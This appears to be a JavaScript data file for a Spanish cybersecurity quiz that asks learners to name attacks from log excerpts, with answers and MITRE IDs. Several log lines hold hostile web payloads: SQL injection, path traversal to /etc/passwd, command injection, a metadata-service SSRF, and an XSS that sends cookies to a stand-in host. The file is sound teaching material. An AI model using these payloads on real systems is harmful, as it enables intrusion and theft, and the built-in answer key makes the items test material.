/* ¿Qué ataque es? La primera opción es la correcta; se barajan al mostrarlas. */
const f = (id, src, log, op, ex, tec) => ({ id, src, log, op, ok: 0, ex, tec })
export const fragmentos = [
  f('spray', 'Windows · Seguridad', `4625 user=aflores  src=203.0.113.45 02:14:01
4625 user=cmendoza src=203.0.113.45 02:14:04
4625 user=dtorres  src=203.0.113.45 02:14:07
4625 user=kruiz    src=203.0.113.45 02:14:10`, ['Password spraying', 'Fuerza bruta contra una cuenta', 'Kerberoasting', 'Contraseña vencida de un servicio'], 'Un origen, muchas cuentas, un intento por cuenta. Así evita el bloqueo por intentos.', 'T1110.003'),
  f('bruta', 'Linux · auth.log', `sshd: Failed password for root from 192.0.2.66 port 40112
sshd: Failed password for root from 192.0.2.66 port 40118
sshd: Failed password for root from 192.0.2.66 port 40125
(842 líneas iguales en 4 minutos)`, ['Fuerza bruta contra una cuenta', 'Password spraying', 'Credential stuffing', 'Escaneo de puertos'], 'Una sola cuenta y muchas claves. En spraying sería al revés.', 'T1110.001'),
  f('stuffing', 'Aplicación web', `POST /login user=ana.p@correo.example   401 ip=198.51.100.4
POST /login user=luis77@correo.example  401 ip=203.0.113.9
POST /login user=mery.q@correo.example  200 ip=192.0.2.51
(40 000 pares usuario-clave distintos, 9 000 IP, 0,4 % de éxito)`, ['Credential stuffing', 'Password spraying', 'Inyección SQL', 'Denegación de servicio'], 'Cada usuario se prueba con una clave propia, sacada de otra filtración. El bajo porcentaje de éxito es típico.', 'T1110.004'),
  f('sqli', 'Nginx · access.log', `GET /productos?id=7%27%20UNION%20SELECT%20usuario,clave%20FROM%20cuentas-- HTTP/1.1" 200 18422`, ['Inyección SQL', 'XSS reflejado', 'Recorrido de directorios', 'Inyección de comandos'], '%27 es una comilla simple y UNION SELECT une otra tabla al resultado. El 200 con mucho contenido sugiere que funcionó.', 'T1190'),
  f('xss', 'Nginx · access.log', `GET /buscar?q=%3Cscript%3Edocument.location%3D%27//recolector.example/%27%2Bdocument.cookie%3C/script%3E HTTP/1.1" 200`, ['XSS reflejado', 'Inyección SQL', 'CSRF', 'SSRF'], '%3Cscript%3E es <script>. El código se ejecutaría en el navegador de quien abra el enlace y enviaría su cookie.', 'T1190'),
  f('lfi', 'Nginx · access.log', `GET /descargar?archivo=..%2f..%2f..%2f..%2fetc%2fpasswd HTTP/1.1" 200 2104`, ['Recorrido de directorios', 'Inyección de comandos', 'Inyección SQL', 'Subida de archivos'], '%2f es «/». Sube carpetas hasta leer un archivo del sistema.', 'T1190'),
  f('cmdi', 'Nginx · access.log', `POST /diagnostico?host=127.0.0.1%3Bid HTTP/1.1" 200
Respuesta: uid=33(www-data) gid=33(www-data)`, ['Inyección de comandos', 'XSS almacenado', 'Recorrido de directorios', 'Fuerza bruta de rutas'], '%3B es «;», que separa órdenes en Linux. La respuesta muestra que «id» se ejecutó en el servidor.', 'T1059'),
  f('ssrf', 'Aplicación web', `POST /importar-imagen url=http://169.254.169.254/latest/meta-data/iam/
Respuesta 200: rol-servidor-web`, ['SSRF', 'CSRF', 'Phishing con enlace', 'Envenenamiento DNS'], 'El servidor pide por el atacante una dirección a la que él no llega. 169.254.169.254 entrega los metadatos y credenciales de la nube.', 'T1190'),
  f('scan', 'Firewall', `deny src=203.0.113.88 dst=198.51.100.10 dpt=21
deny src=203.0.113.88 dst=198.51.100.10 dpt=22
deny src=203.0.113.88 dst=198.51.100.10 dpt=23
deny src=203.0.113.88 dst=198.51.100.10 dpt=25`, ['Escaneo de puertos', 'Denegación de servicio', 'Beaconing', 'Fuerza bruta'], 'Un origen, un destino y muchos puertos seguidos. Es reconocimiento.', 'T1595'),
  f('beacon', 'Proxy', `02:52:00 10.20.30.11 → 198.51.100.23:443 842 bytes
02:53:00 10.20.30.11 → 198.51.100.23:443 842 bytes
02:54:01 10.20.30.11 → 198.51.100.23:443 842 bytes
02:55:00 10.20.30.11 → 198.51.100.23:443 842 bytes`, ['Beaconing de comando y control', 'Exfiltración de datos', 'Actualización de Windows', 'Escaneo de puertos'], 'Intervalo y tamaño casi idénticos: un programa que pide instrucciones.', 'T1071.001'),
  f('dnstun', 'DNS', `TXT ge3tcmrrgy4dsmzr….t1.actualiza-cdn.example
TXT mzxw6ytboi2dgnrr….t1.actualiza-cdn.example
TXT oruxgidjomqgcidu….t1.actualiza-cdn.example`, ['Túnel DNS', 'Envenenamiento de caché DNS', 'Transferencia de zona', 'Phishing'], 'Subdominios largos y aleatorios del mismo dominio: datos que viajan dentro del nombre.', 'T1071.004'),
  f('kerb', 'Controlador de dominio', `4769 user=mrojas servicio=svc_sql   cifrado=0x17
4769 user=mrojas servicio=svc_web   cifrado=0x17
4769 user=mrojas servicio=svc_nomina cifrado=0x17
(18 servicios en 9 segundos)`, ['Kerberoasting', 'DCSync', 'Password spraying', 'Pass-the-hash'], 'Muchos tickets de servicio pedidos con RC4 (0x17) para descifrarlos fuera de línea.', 'T1558.003'),
  f('dcsync', 'Controlador de dominio', `4662 user=soporte_ti objeto=DC=quilla,DC=example
  acceso=DS-Replication-Get-Changes-All
  origen=10.20.30.11 (no es un controlador de dominio)`, ['DCSync', 'Kerberoasting', 'Creación de cuenta', 'Respaldo de Active Directory'], 'Una cuenta cualquiera pide replicar el directorio como si fuera otro controlador: así obtiene los hash de todos.', 'T1003.006'),
  f('psexec', 'Windows · Sistema', `4624 tipo=3 user=soporte_ti src=10.20.30.11
7045 servicio=PSEXESVC ruta=%SystemRoot%\\PSEXESVC.exe`, ['Movimiento lateral con PsExec', 'Escalada con tarea programada', 'Instalación de una actualización', 'Phishing con adjunto'], 'Inicio por red y, un segundo después, un servicio nuevo: PsExec ejecuta órdenes en otro equipo.', 'T1569.002'),
  f('ransom', 'EDR', `vssadmin.exe  (elimina todas las copias de sombra)
archivos.exe  renombra 14 220 archivos a *.bloqueado en 3 minutos
archivos.exe  crea LEEME_PARA_RECUPERAR.txt en cada carpeta`, ['Ransomware', 'Spyware', 'Respaldo nocturno', 'Gusano de red'], 'Primero impide recuperar y luego cifra. Aísla de inmediato: cada minuto cuenta archivos.', 'T1486'),
  f('clear', 'Windows · Seguridad', `03:20:44 1102 El registro de auditoría fue borrado. user=soporte_ti host=SRV-FILES01`, ['Borrado de registros', 'Rotación normal de registros', 'Fallo del agente del SIEM', 'Cambio de directiva'], 'El 1102 casi nunca es rutinario. La rotación automática no lo genera. Por eso los registros deben salir del equipo en el momento.', 'T1685.005'),
  f('arp', 'Wireshark', `10.20.10.1 is at 00:0c:29:5e:10:66
10.20.10.1 is at 00:0c:29:5e:10:66
(duplicate use of 10.20.10.1 detected!)`, ['ARP spoofing', 'DHCP starvation', 'VLAN hopping', 'Inundación de MAC'], 'Otra MAC dice ser la puerta de enlace y nadie se lo preguntó: intermediario en la red local.', 'T1557.002'),
  f('syn', 'Firewall', `SYN 198.18.4.7:1033   → 198.51.100.10:443
SYN 198.18.90.21:4410 → 198.51.100.10:443
SYN 198.19.3.88:2207  → 198.51.100.10:443
(180 000 por segundo, ninguno completa el saludo)`, ['SYN flood', 'Escaneo de puertos', 'Fuerza bruta', 'Beaconing'], 'Muchos orígenes, un puerto y saludos sin terminar: agota la tabla de conexiones.', 'T1498'),
  f('macro', 'Sysmon · evento 1', `ParentImage: C:\\Program Files\\Microsoft Office\\WINWORD.EXE
Image:       C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe
CommandLine: powershell -w hidden … (recortado)`, ['Macro maliciosa', 'Actualización de Office', 'Tarea del administrador', 'Escaneo de vulnerabilidades'], 'La relación padre-hijo lo delata: Word no necesita PowerShell.', 'T1059.001'),
  f('mfa', 'Proveedor de identidad', `11:10 clave correcta, MFA rechazado
11:11 clave correcta, MFA rechazado
11:12 clave correcta, MFA sin respuesta
11:14 clave correcta, MFA APROBADO`, ['Fatiga de MFA', 'Credential stuffing', 'Robo de token', 'Cuenta bloqueada'], 'Ya tenía la clave e insistió hasta que alguien aceptó. La coincidencia de número lo evita.', 'T1621'),
]
